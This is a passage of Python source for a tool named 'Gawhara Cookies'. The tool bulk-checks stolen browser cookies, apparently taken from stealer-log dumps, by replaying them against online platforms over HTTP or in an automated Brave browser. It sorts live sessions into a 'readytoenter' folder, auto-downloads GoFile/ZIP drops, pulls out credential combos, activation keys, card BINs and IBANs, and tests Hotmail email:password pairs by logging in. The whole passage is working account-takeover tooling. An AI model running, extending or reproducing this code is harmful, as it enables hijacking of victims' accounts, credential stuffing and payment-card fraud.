    ).strip().lower() != "n"

    auto_fetch_drops = input(f"  {YELLOW}>> Auto-fetch & unpack GoFile/ZIP links found inside text/promo files? (y/n) [default y]: {RESET}").strip().lower() != "n"

    use_smart_fallback = False
    if not use_brave and can_use_brave:
        use_smart_fallback = input(f"  {YELLOW}>> Auto-recheck HTTP misses with Brave (Smart Fallback)? (y/n) [default y]: {RESET}").strip().lower() != "n"

    use_cache = input(f"  {YELLOW}>> Use Smart Cache (6h TTL) & Change Tracker? (y/n) [default y]: {RESET}").strip().lower() != "n"
    cache_only = False
    if use_cache:
        cache_only = input(f"  {YELLOW}>> Cache-Only mode (no live network requests)? (y/n) [default n]: {RESET}").strip().lower() == "y"

    cache_data = load_json_file(CACHE_FILE) if use_cache else {}
    history_data = load_json_file(HISTORY_FILE) if use_cache else {}

    min_days_raw = input(f"  {YELLOW}>> Minimum remaining days filter (or Enter for all): {RESET}").strip()
    min_days_filter = float(min_days_raw) if min_days_raw.replace(".", "", 1).isdigit() else None

    only_changed_filter = input(f"  {YELLOW}>> Show ONLY accounts with detected changes? (y/n) [default n]: {RESET}").strip().lower() == "y"

    print(f"  {WHITE}{BOLD}  [ SORT RESULTS BY ]{RESET}")
    print(f"   {CYAN}[1]{RESET} Scan Order   {CYAN}[2]{RESET} Detected Changes First   {CYAN}[3]{RESET} Platform Name")
    sort_mode = input(f"  {YELLOW}>> Choose Sort [1-3, default 1]: {RESET}").strip() or "1"

    sample_raw = input(f"  {YELLOW}>> Quick Sample Limit (number of files, or Enter for all): {RESET}").strip()
    sample_limit = int(sample_raw) if sample_raw.isdigit() and int(sample_raw) > 0 else None

    auto_open = input(f"  {YELLOW}>> Auto-open HTML Report in browser when done? (y/n) [default y]: {RESET}").strip().lower() != "n"

    threads = 20
    if not use_brave:
        t_in = input(f"  {YELLOW}>> Parallel Speed Threads [default 20, max 50]: {RESET}").strip()
        if t_in.isdigit() and 1 <= int(t_in) <= 50:
            threads = int(t_in)

    show_browser = False
    if use_brave:
        show_browser = input(f"  {YELLOW}>> Watch Brave window open each account? (y/n): {RESET}").strip().lower() == "y"

    target_path = input(f"  {YELLOW}>> Drag & drop your INPUT FOLDER or FILE here: {RESET}").strip().strip('"')
    custom_export_raw = input(f"  {YELLOW}>> Drag & drop EXPORT FOLDER (or Enter for separate Gawhara_Exports folder): {RESET}").strip().strip('"')

    if os.path.isfile(target_path):
        base_dir = os.path.dirname(target_path)
        files_to_scan = [target_path]
        skipped_count = 0
    elif os.path.isdir(target_path):
        base_dir = target_path
        print(f"  {GRAY}[*] Indexing cookie & archive files across all folders...{RESET}", flush=True)
        files_to_scan, skipped_count = collect_valid_candidate_files(target_path)
    else:
        print(f"  {RED}[X] Invalid path!{RESET}")
        return

    if sample_limit is not None:
        files_to_scan = files_to_scan[:sample_limit]

    export_base = resolve_export_base_dir(base_dir, custom_export_raw)
    safe_mode_name = mode_label.replace(" / ", "_").replace(" ", "_")
    out_root = os.path.join(export_base, f"Gawhara_Results_{safe_mode_name}")
    for cat in ["fake", "expired", "notsure", "readytoenter"]:
        os.makedirs(os.path.join(out_root, cat), exist_ok=True)
    for sub_type in ["combos", "keys", "bins", "links"]:
        os.makedirs(os.path.join(out_root, "extracted_types", sub_type), exist_ok=True)

    total = len(files_to_scan)
    print(f"\n  {CYAN}[Gawhara Cookies v11.15] Scanning {total} candidate file(s) (Skipped {skipped_count} non-cookie files)...{RESET}", flush=True)
    print(f"  {GREEN}[→] Export Destination: {WHITE}{out_root}{RESET}", flush=True)
    print(f"  {YELLOW}[*] Combo Endpoint Check: {WHITE}{'ENABLED' if enable_combo_endpoint_check else 'DISABLED'}{RESET}", flush=True)
    if use_double_check:
        print(f"  {MAGENTA}[*] Double-Check Slow Background active (Delay: {slow_delay_sec}s/item){RESET}", flush=True)
    print(f"  {GRAY}" + "=" * 96 + f"{RESET}", flush=True)

    working_count = 0
    non_ready_count = 0
    cached_total = 0
    checked_count = 0
    results_records = []
    change_log_records = []
    diagnostics_records = []
    bins_records = []
    mailpass_records = []
    links_records = []
    combos_records = []
    keys_records = []
    fallback_candidates = [] if use_smart_fallback else None
    start_time = time.time()

    slow_queue = queue.Queue() if (use_double_check and not use_brave and not cache_only) else None
    stop_slow_event = threading.Event()
    stats_lock_holder = {
        "lock": threading.Lock(),
        "queued_for_slow": 0,
        "confirmed_ready": 0,
        "demoted_false_positive": 0,
        "non_ready_count": 0
    }
    slow_worker = None
    if slow_queue is not None:
        slow_worker = start_slow_background_worker(
            slow_queue, stop_slow_event, slow_delay_sec, out_root,
            results_records, change_log_records, diagnostics_records, bins_records,
            cache_data, history_data, use_cache, stats_lock_holder
        )

    if not use_brave:
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {
                executor.submit(
                    process_single_file_http,
                    fp, base_dir, choice, out_root,
                    results_records, change_log_records, diagnostics_records, bins_records, mailpass_records, links_records, combos_records, keys_records,
                    cache_data, history_data, use_cache, cache_only, auto_fetch_drops, enable_combo_endpoint_check,
                    min_days_filter, only_changed_filter, fallback_candidates, slow_queue, stats_lock_holder
                ): fp
                for fp in files_to_scan
            }
            for future in as_completed(futures):
                checked_count += 1
                w, nr, c_hits = future.result()
                working_count += w
                non_ready_count += nr
                cached_total += c_hits
                with PRINT_LOCK:
                    print(
                        f"  {GRAY}[HTTP Progress: {checked_count}/{total}] Ready: {GREEN}{working_count}{GRAY} | Combos: {CYAN}{len(combos_records)}{GRAY} | Keys: {CYAN}{len(keys_records)}{GRAY} | Links: {CYAN}{len(links_records)}{GRAY} | Non-Ready: {RED}{non_ready_count}{RESET}",
                        flush=True
                    )

        if use_smart_fallback and fallback_candidates:
            print(f"\n  {YELLOW}[*] Smart Fallback: Rechecking {len(fallback_candidates)} candidate session(s) in Brave...{RESET}", flush=True)
            driver = None
            try:
                driver = init_brave_driver(brave_exe, False)
                if driver is not None:
                    now_ts = time.time()
                    for b_idx, (platform, fmt, out_filename, filepath, ce_cookies, sig_hash, expiry_info, days_left, label_path, prev_status, prev_reason, prev_bins, prev_entries) in enumerate(fallback_candidates, 1):
                        print(f"  {GRAY}[Brave {b_idx}/{len(fallback_candidates)}] Testing {platform['name']} -> {label_path}{RESET}", flush=True)
                        status, changed, final_ce, account_info, page_src, reason = check_with_existing_brave(driver, platform, ce_cookies)
                        merged_entries = prev_entries + analyze_bin_entries(account_info, page_src)
                        merged_bins = list(dict.fromkeys(prev_bins + extract_bins_from_texts(account_info, page_src)))
                        if status in ["WORKING_UNCHANGED", "WORKING_CHANGED"]:
                            if use_cache:
                                cache_data[sig_hash] = {
                                    "ts": now_ts,
                                    "status": status,
                                    "account": account_info,
                                    "bins": merged_bins,
                                    "bin_entries": merged_entries
                                }
                            changes_list, change_buckets = evaluate_account_changes(platform["key"], sig_hash, account_info, changed, page_src, history_data)
                            if passes_filters(days_left, changes_list, min_days_filter, only_changed_filter):
                                working_count += 1
                                print(f"  [{GREEN}READY (BRAVE){RESET}] | {CYAN}{platform['name']:<18}{RESET} | {fmt:<11} | {label_path}", flush=True)
                                save_ready_outputs(
                                    out_root, platform, fmt, out_filename, filepath, final_ce,
                                    changed, account_info, expiry_info, changes_list, change_buckets,
                                    merged_bins, merged_entries, results_records, change_log_records, bins_records
                                )
                        else:
                            non_ready_count += 1
                            cat, diag_reason = classify_non_ready_category(platform, ce_cookies, days_left, status, reason or prev_reason)
                            save_categorized_file(out_root, cat, out_filename, filepath)
                            if use_cache:
                                cache_data[sig_hash] = {
                                    "ts": now_ts,
                                    "status": status,
                                    "category": cat,
                                    "account": "",
                                    "bins": merged_bins,
                                    "bin_entries": merged_entries
                                }
                            diagnostics_records.append({
                                "file": label_path,
                                "category": cat,
                                "platform": platform["name"],
                                "bins": merged_bins,
                                "reason": diag_reason
                            })
            finally:
                if driver:
                    try:
                        driver.quit()
                    except Exception:
                        pass
    else:
        driver = None
        try:
            driver = init_brave_driver(brave_exe, show_browser)
            if driver is not None:
                now_ts = time.time()
                for idx, filepath in enumerate(files_to_scan, 1):
                    rel_path = os.path.relpath(filepath, base_dir)
                    filename = os.path.basename(filepath)
                    parent_tag = os.path.dirname(rel_path).replace(os.sep, "_")
                    unique_tag = f"{parent_tag}_{filename}" if parent_tag else filename

                    chunks, raw_content = parse_cookie_chunks(filepath)
                    m3u_links_found, iban_bins_found = extract_m3u_and_iban_records(raw_content, unique_tag)
                    file_bin_entries = analyze_bin_entries(rel_path, raw_content) + iban_bins_found
                    file_bins = extract_bins_from_texts(rel_path, raw_content)
                    mailpass_pairs = extract_hotmail_mailpass_lines(raw_content)
                    extracted_links = extract_external_links(raw_content, unique_tag) + m3u_links_found
                    extracted_combos = extract_combos_with_meta(
                        raw_content, unique_tag, enable_endpoint_check=(enable_combo_endpoint_check and not cache_only)
                    )
                    extracted_keys = extract_activation_keys(raw_content, unique_tag)

                    for lk in extracted_links:
                        links_records.append(lk)
                    if extracted_combos:
                        combos_records.extend(extracted_combos)
                    if extracted_keys:
                        keys_records.extend(extracted_keys)
                    if file_bin_entries:
                        record_bin_details(bins_records, "Extracted BIN", "extracted_bins", "", unique_tag, file_bin_entries)

                    if mailpass_pairs:
                        for mp in mailpass_pairs:
                            if not cache_only:
                                mp_status, mp_detail = check_hotmail_mailpass_once(mp["email"], mp["password"])
                            else:
                                mp_status, mp_detail = "MAILPASS_CACHED", "Parsed from file"
                            mailpass_records.append({
                                "timestamp": datetime.now().isoformat(timespec="seconds"),
                                "email": mp["email"],
                                "raw": mp["raw"],
                                "status": mp_status,
                                "detail": mp_detail,
                                "source_file": unique_tag
                            })

                    if not chunks:
                        non_ready_count += 1
                        save_categorized_file(out_root, "notsure" if (extracted_links or extracted_combos or extracted_keys or file_bin_entries) else "fake", unique_tag, filepath)
                        diagnostics_records.append({"file": rel_path, "category": "notsure", "platform": "Unknown", "bins": file_bins, "reason": "Extracted Payloads or Empty Cookie File"})
                        continue

                    for cookies_dict, domains, fmt, structured_list, suffix in chunks:
                        matched_platforms = detect_matching_platforms(domains, cookies_dict, rel_path, choice)
                        if not matched_platforms:
                            continue
                        out_filename = make_tagged_filename(unique_tag, suffix)

                        for platform in matched_platforms:
                            ce_cookies = prepare_cookies(structured_list, platform)
                            if not ce_cookies:
                                non_ready_count += 1
                                save_categorized_file(out_root, "fake", out_filename, filepath)
                                diagnostics_records.append({"file": rel_path + suffix, "category": "fake", "platform": platform["name"], "bins": file_bins, "reason": "No Valid Domain-Matched Cookies Prepared"})
                                continue

                            sig_hash = compute_session_hash(platform["key"], ce_cookies, platform["cookie_keys"])
                            if is_duplicate_session(sig_hash):
                                continue

                            expiry_info, days_left = analyze_expiry(ce_cookies)
                            if days_left is not None and days_left <= 0:
                                non_ready_count += 1
                                save_categorized_file(out_root, "expired", out_filename, filepath)
                                diagnostics_records.append({"file": rel_path + suffix, "category": "expired", "platform": platform["name"], "bins": file_bins, "reason": "Cookie Expiration Passed"})
                                continue

                            if use_cache and sig_hash in cache_data and (now_ts - cache_data[sig_hash].get("ts", 0) <= CACHE_TTL_SECONDS):
                                cached_total += 1
                                entry = cache_data[sig_hash]
                                if entry.get("status") in ["WORKING_UNCHANGED", "WORKING_CHANGED"]:
                                    changed = entry.get("status") == "WORKING_CHANGED"
                                    account_info = entry.get("account", "Cached Session")
                                    merged_bins = list(dict.fromkeys(file_bins + entry.get("bins", [])))
                                    merged_entries = file_bin_entries + entry.get("bin_entries", [])
                                    changes_list, change_buckets = evaluate_account_changes(platform["key"], sig_hash, account_info, changed, "", history_data)
                                    if passes_filters(days_left, changes_list, min_days_filter, only_changed_filter):
                                        working_count += 1
                                        save_ready_outputs(
                                            out_root, platform, fmt, out_filename, filepath, ce_cookies,
                                            changed, account_info, expiry_info, changes_list, change_buckets,
                                            merged_bins, merged_entries, results_records, change_log_records, bins_records
                                        )
                                else:
                                    non_ready_count += 1
                                    cat = entry.get("category", "fake")
                                    save_categorized_file(out_root, cat, out_filename, filepath)
                                continue

                            if cache_only:
                                continue

                            print(f"  {GRAY}[{idx}/{total}] Brave Testing {platform['name']} -> {(rel_path + suffix)[:40]}...{RESET}", flush=True)
                            status, changed, final_ce, account_info, page_src, reason = check_with_existing_brave(driver, platform, ce_cookies)
                            merged_entries = file_bin_entries + analyze_bin_entries(account_info, page_src)
                            merged_bins = list(dict.fromkeys(file_bins + extract_bins_from_texts(account_info, page_src)))

                            if status in ["WORKING_UNCHANGED", "WORKING_CHANGED"]:
                                if use_cache:
                                    cache_data[sig_hash] = {
                                        "ts": now_ts,
                                        "status": status,
                                        "account": account_info,
                                        "bins": merged_bins,
                                        "bin_entries": merged_entries
                                    }
                                changes_list, change_buckets = evaluate_account_changes(platform["key"], sig_hash, account_info, changed, page_src, history_data)
                                if not passes_filters(days_left, changes_list, min_days_filter, only_changed_filter):
                                    continue

                                working_count += 1
                                tag = f"{YELLOW}READY (CHANGED){RESET}" if (changed or changes_list) else f"{GREEN}READY (SAME)   {RESET}"
                                print(f"  [{tag}] | {CYAN}{platform['name']:<18}{RESET} | {fmt:<11} | {rel_path}{suffix}", flush=True)
                                save_ready_outputs(
                                    out_root, platform, fmt, out_filename, filepath, final_ce,
                                    changed, account_info, expiry_info, changes_list, change_buckets,
                                    merged_bins, merged_entries, results_records, change_log_records, bins_records
                                )
                            else:
                                non_ready_count += 1
                                cat, diag_reason = classify_non_ready_category(platform, ce_cookies, days_left, status, reason)
                                save_categorized_file(out_root, cat, out_filename, filepath)
                                if use_cache:
                                    cache_data[sig_hash] = {
                                        "ts": now_ts,
                                        "status": status,
                                        "category": cat,
                                        "account": "",
                                        "bins": merged_bins,
                                        "bin_entries": merged_entries
                                    }
                                diagnostics_records.append({
                                    "file": rel_path + suffix,
                                    "category": cat,
                                    "platform": platform["name"],
                                    "bins": merged_bins,
                                    "reason": diag_reason
                                })
        finally:
            if driver:
                try:
                    driver.quit()
                except Exception:
                    pass

    if slow_queue is not None:
        rem = slow_queue.qsize()
        if rem > 0:
            print(f"\n  {CYAN}[*] Waiting for Slow Background Double-Check to finish {rem} remaining item(s)...{RESET}", flush=True)
        slow_queue.join()
        stop_slow_event.set()
        if slow_worker:
            slow_worker.join(timeout=5.0)
        with stats_lock_holder["lock"]:
            non_ready_count += stats_lock_holder["non_ready_count"]
            demoted_total = stats_lock_holder["demoted_false_positive"]
            confirmed_total = stats_lock_holder["confirmed_ready"]
    else:
        demoted_total = 0
        confirmed_total = 0

    if use_cache:
        save_json_file(CACHE_FILE, cache_data)
        save_json_file(HISTORY_FILE, history_data)

    sorted_results = sort_results(results_records, sort_mode)
    total_time = time.time() - start_time
    report_file, csv_file, json_file, changelog_file, diag_file, bins_file, mp_json_file, mp_txt_file, links_json_file, links_txt_file, combos_json_file, combos_txt_file, keys_json_file, keys_txt_file = generate_html_and_exports(
        out_root, sorted_results, change_log_records, diagnostics_records, bins_records, mailpass_records, links_records, combos_records, keys_records, total_time
    )

    live_ep_count = sum(1 for c in combos_records if c.get("endpoint_status") == "LIVE_ENDPOINT")
    unver_ep_count = sum(1 for c in combos_records if c.get("endpoint_status") == "UNVERIFIED")
    err_ep_count = sum(1 for c in combos_records if c.get("endpoint_status") == "ERROR")

    print(f"  {GRAY}" + "=" * 96 + f"{RESET}", flush=True)
    print(f"  {GREEN}{BOLD}[✓] Scan Completed in {total_time:.1f}s!{RESET}  ReadyCookies: {GREEN}{len(sorted_results)}{RESET} | Combos: {CYAN}{len(combos_records)}{RESET} (LIVE_ENDPOINT:{GREEN}{live_ep_count}{RESET}/UNVERIFIED:{YELLOW}{unver_ep_count}{RESET}/ERROR:{RED}{err_ep_count}{RESET}) | Keys: {CYAN}{len(keys_records)}{RESET} | BINs: {CYAN}{len(bins_records)}{RESET} | Links: {CYAN}{len(links_records)}{RESET} | Fake/Expired/NotSure: {RED}{non_ready_count}{RESET}", flush=True)
    print(f"  {CYAN}[→] Export Folder                :{RESET} {WHITE}{out_root} (fake / expired / notsure / readytoenter / extracted_types){RESET}", flush=True)
    print(f"  {MAGENTA}[★] Interactive HTML Report        :{RESET} {WHITE}{report_file}{RESET}", flush=True)
    print(f"  {YELLOW}[+] Extracted Types Folders        :{RESET} {WHITE}{os.path.join(out_root, 'extracted_types')}{{combos,keys,bins,links}}{RESET}", flush=True)

    if auto_open and os.path.exists(report_file):
        try:
            webbrowser.open(f"file://{os.path.abspath(report_file)}")
        except Exception:
            pass


if __name__ == "__main__":
    main()
